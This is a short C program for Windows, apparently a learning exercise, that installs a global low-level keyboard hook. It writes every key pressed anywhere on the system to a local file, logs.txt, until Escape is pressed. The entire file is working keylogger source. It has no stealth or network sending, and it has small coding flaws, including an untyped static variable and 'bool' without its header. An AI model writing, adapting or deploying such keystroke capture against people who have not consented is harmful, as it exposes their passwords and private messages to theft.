#include <stdio.h>
#include <windows.h>

static HHOOK hook;
static MSG msg;
static bool run = true;

static log_logger = false;

// processes the event,things we can do here: "read,prevent..."
LRESULT CALLBACK hook_proc(int code,WPARAM wparam ,LPARAM lparam){
    if(log_logger) printf("Key pressed fr fr\n");
    // check if the code is a HC_ACTION and the type of key event is press (i think there is hold and stuff)
    if(code == HC_ACTION && wparam == WM_KEYDOWN){
        // struct that holds info about the message
        KBDLLHOOKSTRUCT* p = (KBDLLHOOKSTRUCT*)lparam;
        if(p->vkCode == VK_ESCAPE){
            run = false;
            UnhookWindowsHookEx(hook);
            printf("Unhooked, work is done\n");
            PostQuitMessage(0);
            return 0;
        }
        FILE* fd = fopen("logs.txt","a+");
        if(fd == NULL){
            printf("Error opening log file\n");
            goto defer;
        }
        DWORD key = p->vkCode;
        fprintf(fd,"%c",MapVirtualKeyA(key,MAPVK_VK_TO_CHAR));
        fclose(fd);
    }

defer:
    // has to return this as part of the API
    return CallNextHookEx(hook,code,wparam,lparam);
}

int main(void){
    // attempt to install a hool
    hook = SetWindowsHookExA(WH_KEYBOARD_LL,hook_proc,NULL,0);
    if(hook == NULL){
        printf("Installation failed, Something went wrong!\n");
        return 1;
    }
    printf("Installation Succeeded!\n");
    
    // setting up the interception loop
    while(run && GetMessage(&msg,NULL,0,0)){
        TranslateMessage(&msg);
        DispatchMessage(&msg);
    }
    return 0;
}
